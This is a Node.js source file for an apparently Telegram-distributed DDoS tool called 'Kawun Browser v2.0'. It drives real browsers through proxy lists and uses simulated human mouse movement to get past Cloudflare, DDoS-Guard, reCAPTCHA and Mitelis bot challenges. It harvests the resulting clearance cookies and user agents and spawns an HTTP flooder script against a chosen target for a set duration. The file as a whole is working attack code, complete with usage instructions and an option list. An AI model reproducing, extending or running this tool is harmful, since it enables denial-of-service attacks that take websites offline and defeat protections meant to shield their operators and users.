const { connect } = require("puppeteer-real-browser");
const fs = require("fs");
const { spawn } = require("child_process");

const sleep = ms => new Promise(r => setTimeout(r, ms));

function timestamp() {
    return new Date()
        .toLocaleTimeString("tr-TR", { hour12: false }); // HH:MM:SS
}

function log(proxy, message, type = "INFO") {
    if (type=="WARN"){
        console.log(`[${timestamp()}] [\x1b[33m${type}\x1b[0m] ${message}`);
    }else{
        console.log(`[${timestamp()}] [\x1b[36m${type}\x1b[0m] ${message}`);
    }
    
}

const target = process.argv[2];
let remaining = parseInt(process.argv[3]);
const rate = process.argv[4] || "64";
const proxyFile = process.argv[5];
const headless = process.argv.includes('--headless');
const limtis = process.argv.includes('--ratelimit');
const debug = process.argv.includes('--debug');
const stealth = process.argv.includes('--stealth');
const adaptive = process.argv.includes('--adaptive');
const cache = process.argv.includes('--cache');
const timeout = process.argv.includes('--timeout');
const colorsascii = {
    reset: "\x1b[0m",
    bright: "\x1b[1m",
    dim: "\x1b[2m",
    underscore: "\x1b[3m",
    blink: "\x1b[5m",
    reverse: "\x1b[7m",
    hidden: "\x1b[8m",

    fg: {
        black: "\x1b[1m\x1b[30m",
        red: "\x1b[1m\x1b[31m",
        green: "\x1b[1m\x1b[32m",
        yellow: "\x1b[1m\x1b[33m",
        blue: "\x1b[1m\x1b[34m",
        magenta: "\x1b[1m\x1b[35m",
        cyan: "\x1b[1m\x1b[36m",
        white: "\x1b[1m\x1b[37m",
    },
    bg: {
        black: "\x1b[1m\x1b[40m",
        red: "\x1b[1m\x1b[41m",
        green: "\x1b[1m\x1b[42m",
        yellow: "\x1b[1m\x1b[43m",
        blue: "\x1b[1m\x1b[44m",
        magenta: "\x1b[1m\x1b[45m",
        cyan: "\x1b[1m\x1b[46m",
        white: "\x1b[1m\x1b[47m",
    }
};

if (!target || !remaining || !proxyFile) {
  const ESC = s => `\x1b[${s}m`;
  const style = {
    reset: ESC('0'),
    bold: ESC('1'),
    italic: ESC('3'),
    dim: ESC('2'),
    fgRGB: (r,g,b) => ESC(`38;2;${r};${g};${b}`),
  };


  const BOLD   = style.bold;


  const TEXT    = style.fgRGB(190, 190, 190);  // gri ton
  const CYAN    = style.fgRGB(100, 220, 255);  // açık mavi
  const GREEN   = style.fgRGB(120, 255, 160);  // yeşilimsi
  const YELLOW  = style.fgRGB(255, 220, 120);  // sarımsı

  console.clear();


  // usage
    console.log(`${YELLOW}${BOLD}\x1b[1m\x1b[38;2;64;224;208mKawun Browser ${colorsascii.fg.red}(${colorsascii.fg.white}v2.0${colorsascii.fg.red})${colorsascii.fg.white} ${colorsascii.fg.white}Telegram: \x1b[1m\x1b[38;2;255;120;50m@Rootkawun${colorsascii.fg.white}`);
  console.log(`${YELLOW}${BOLD}Usage${colorsascii.fg.white}`);
  console.log(`${colorsascii.fg.white} node kawunv2.js ${colorsascii.fg.blue}<${colorsascii.fg.white}target${colorsascii.fg.blue}> ${colorsascii.fg.blue}<${colorsascii.fg.white}duration${colorsascii.fg.blue}> ${colorsascii.fg.blue}<${colorsascii.fg.white}rate${colorsascii.fg.blue}> ${colorsascii.fg.blue}<${colorsascii.fg.white}proxyfile${colorsascii.fg.blue}> ${colorsascii.fg.blue}[${colorsascii.fg.white}options${colorsascii.fg.blue}]\n${colorsascii.fg.white}`);

  // features
  console.log(`${YELLOW}${BOLD}Features${colorsascii.fg.white}`);
  console.log(`${colorsascii.fg.red} • ${colorsascii.fg.white}Cloudflare Captcha / UAM / JS / Business / Likely Human`);
  console.log(`${colorsascii.fg.red} • ${colorsascii.fg.white}DDoS-Guard JS / 5s Challenge`);
  console.log(`${colorsascii.fg.red} • ${colorsascii.fg.white}Recaptcha V3 / Recaptcha V2 Invisible`);
  console.log(`${colorsascii.fg.red} • ${colorsascii.fg.white}Mitelis JS / Mouse Move Challenge\n${colorsascii.fg.white}`);

  // options
  console.log(`${YELLOW}${BOLD}Options${colorsascii.fg.white}`);
  console.log(`${CYAN} --headless   ${colorsascii.fg.white}${colorsascii.fg.white}Run browsers in headless mode`);
  console.log(`${CYAN} --redirect   ${colorsascii.fg.white}${colorsascii.fg.white}Enable url redirect following`);
  console.log(`${CYAN} --ratelimit  ${colorsascii.fg.white}${colorsascii.fg.white}Auto-detect and adapt to rate limits`);
  console.log(`${CYAN} --debug      ${colorsascii.fg.white}${colorsascii.fg.white}Verbose output and status codes`);
  console.log(`${CYAN} --stealth    ${colorsascii.fg.white}${colorsascii.fg.white}Human-like interaction timing`);
  console.log(`${CYAN} --adaptive   ${colorsascii.fg.white}${colorsascii.fg.white}Adjust strategy dynamically`);
  console.log(`${CYAN} --cache      ${colorsascii.fg.white}${colorsascii.fg.white}Randomize cache parameters like "?fwfw=ggg"\n${colorsascii.fg.white}`);


  process.exit(1);
}



// ıyy
let proxies;
try {
    proxies = fs.readFileSync(proxyFile, "utf8")
        .split("\n")
        .map(l => l.trim())
        .filter(Boolean);
} catch {
    console.log("Error: Cannot read proxy file!");
    process.exit(1);
}

setInterval(() => {
    if (remaining > 0) remaining--;
    else {
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | Attack Completed.`)
        process.exit(0);
    }
}, 1000);
async function randomMouseMove(page, duration = 3000) {
    const viewport = page.viewport();
    const endTime = Date.now() + duration;
    while (Date.now() < endTime) {
        const x = Math.random() * viewport.width;
        const y = Math.random() * viewport.height;
        await page.mouse.move(x, y, { steps: 10 });
        await sleep(100 + Math.random() * 200);
    }
}
// Random Chrome UA
const chromeVersions = ["139.0.0.0"];
function randomChromeUA() {
    const osList = ["Windows NT 10.0; Win64; x64"];
    const version = chromeVersions[Math.floor(Math.random() * chromeVersions.length)];
    const os = osList[Math.floor(Math.random() * osList.length)];
    return `Mozilla/5.0 (${os}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${version} Safari/537.36`;
}

function saveProxy(proxy) {
    const proxyStr = proxy;
    const file = "kwnproooooooooooooooooooooooooooooooxy.txt";

    if (!fs.existsSync(file)) {
        fs.writeFileSync(file, proxyStr + "\n");
    } else {
        const content = fs.readFileSync(file, "utf8");
        if (!content.includes(proxyStr)) {
            fs.appendFileSync(file, proxyStr + "\n");
        }
    }
}
const totalProxies = 26; 
const concurrentBrowsers =8; 

const fetchAndFlood = async (proxy) => {
    const [host, port] = proxy.split(":");
    let browser = null, page = null;

    try {
        ({ browser, page } = await connect({
            headless,
            fingerprint: true,
            turnstile: true,
            tf: true,
            ignoreHTTPSErrors: true,
            args: [`--proxy-server=${host}:${port}`, '--start-maximized', '--window-size=1920,1080',  '--no-sandbox',
  '--disable-setuid-sandbox',
  '--disable-background-networking',
  '--disable-features=NetworkService',
  '--disable-default-apps',
  '--disable-popup-blocking'],
            defaultViewport: null
        }));
        await page.setViewport({ width: 1920, height: 1080 });
        await page.setUserAgent(randomChromeUA());
        await page.goto(target, { waitUntil: "networkidle2", timeout: 1000 }).catch(() => {});
        await sleep(10500);

        const html = await page.content();
        const idMatch = html.split('.</p><div id="')[1]?.split('"')[0];
        const captchaElement = idMatch ? await page.$(`div#${idMatch} > div:first-child`) : null;
        const start = Date.now();
        let solved = false;
        
        const cppmitelis = await page.$('.checkbox-wrapper-4');
        if (cppmitelis) {
            await randomMouseMove(page, 1000)
            console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | \x1b[1m\x1b[38;2;255;120;50mMitelis CAPTCHA${colorsascii.fg.white} | Proxy: \x1b[3m\x1b[1m${colorsascii.fg.cyan}${proxy}${colorsascii.fg.white}\x1b[0m `)

            await page.evaluate(() => {
                const area = document.getElementById('checkbox-area');
                if (area) area.style.display = 'block';
            });

            const viewport = page.viewport();
            for (let i = 0; i < 30; i++) { 
                await page.mouse.move(Math.random() * viewport.width, Math.random() * viewport.height, { steps: 10 });
                await sleep(100 + Math.random() * 200);
            }

            const hostElem = await page.$('.checkbox-wrapper-4');
            if (hostElem) {
                solved = false;
                while (!solved) {
                    try {
                        const shadowRootHandle = await hostElem.evaluateHandle(el => el.shadowRoot || el);
                        const checkbox = await shadowRootHandle.$('input[type="checkbox"]');
                        if (checkbox) {
                            const box = await checkbox.boundingBox();
                            if (box) {
                                await page.mouse.move(box.x + box.width/2, box.y + box.height/2, { steps: 15 });
                                await sleep(100 + Math.random()*200);
                                await page.mouse.click(box.x + box.width/2, box.y + box.height/2);
                                await randomMouseMove(page, 1000);
                            }
                        }

                        await sleep(500);
                        const cookies = await page.cookies();
                        const cf = cookies.find(c => c.name === "mitelis.session");
                        if (cf) solved = true;
                    } catch (e) {
                        await sleep(500);
                    }
                }
            }

        } else if (captchaElement) {
            const box = await captchaElement.boundingBox();
            if (box) {
                console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | \x1b[1m\x1b[38;2;255;120;50mCloudflare CAPTCHA${colorsascii.fg.white} | Proxy: \x1b[3m\x1b[1m${colorsascii.fg.cyan}${proxy}${colorsascii.fg.white}\x1b[0m `)
                await page.mouse.click(box.x + 20, box.y + 20);

                while (!solved) {
                    await sleep(500);
                    const cookies = await page.cookies();
                    const cf = cookies.find(c => c.name === "cf_clearance");
                    if (cf) {
                        solved = true;
                    } else {
                        solved = false
                    }
                }
            } else {
                console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | \x1b[1m\x1b[38;2;255;120;50mFailed${colorsascii.fg.white} | Proxy: \x1b[3m\x1b[1m${colorsascii.fg.cyan}${proxy}${colorsascii.fg.white}\x1b[0m `)
            }
        }

        if (!solved) {
            await randomMouseMove(page, 200)
        }

        const cookies = (await page.cookies()).map(c => `${c.name}=${c.value}`).join("; ");
        const userAgent = await page.evaluate(() => navigator.userAgent);
        const title = await page.title();
        const duration = ((Date.now() - start) / 1000).toFixed(2);

        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | ${colorsascii.fg.white}Proxy: \x1b[3m\x1b[1m${colorsascii.fg.cyan}${proxy}${colorsascii.fg.white}\x1b[0m`)
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | ${colorsascii.fg.white}Page Title: ${colorsascii.fg.green}${colorsascii.fg.white}${title}`)
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | ${colorsascii.fg.white}Cookie: ${colorsascii.fg.green}${cookies}`)
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | ${colorsascii.fg.white}User-Agent: ${colorsascii.fg.green}${userAgent}`)
        if (title === "Go Dstat Bot"){
            saveProxy(proxy+"\n")
        }
        
        await browser.close();

        return { host, port, cfCookie: cookies, userAgent };
    } catch (err) {
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | \x1b[1m\x1b[38;2;255;120;50mProxy Error${colorsascii.fg.white} | Proxy: \x1b[3m\x1b[1m${colorsascii.fg.cyan}${proxy}${colorsascii.fg.white}\x1b[0m`)
        try { if (page) await page.close(); if (browser) await browser.close(); } catch {}
        return null;
    }
};

const runBatches = async (proxies, batchSize) => {
    for (let i = 0; i < proxies.length; i += batchSize) {
        const batch = proxies.slice(i, i + batchSize);
        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | Processing batch ${Math.floor(i/batchSize) + 1}/${Math.ceil(proxies.length/batchSize)} with ${batch.length} proxies`);
        
        const results = await Promise.all(batch.map(p => fetchAndFlood(p)));
        const valid = results.filter(r => r);

        console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | Batch ${Math.floor(i/batchSize) + 1} completed: ${valid.length}/${batch.length} successful`);

        for (const p of valid) {
            const durationLeft = Math.max(1, remaining);
            const args = [
                "jubb4lyflooder.js",
                target,
                String(durationLeft),
                "1", rate, proxyFile,
                "--ip", `${p.host}:${p.port}`,
                "--ua", p.userAgent,
                "--cookie", p.cfCookie,
                "--ratelimit", limtis,
                "--debug", debug,
                "--stealth", stealth,
                "--adaptive", adaptive,
                "--cache", cache
            ];
            
           spawn("node", args, { stdio: "inherit" });
        }

        
        if (i + batchSize < proxies.length) {
            await sleep(2000);
        }
    }
};

// Main
(async () => {
    console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | (\x1b[1m\x1b[38;2;64;224;208m${target.replace("https://","").replace("http://","").split("/")[0]}${colorsascii.fg.white}) | Launching Attack....`)
    console.log(`${colorsascii.fg.white}[\x1b[38;5;45mJS/BROWSER${colorsascii.fg.white}] | Total proxies: ${totalProxies}, Concurrent browsers: ${concurrentBrowsers}`)
    
    await runBatches(proxies.slice(0, totalProxies), concurrentBrowsers);
    
    
})();
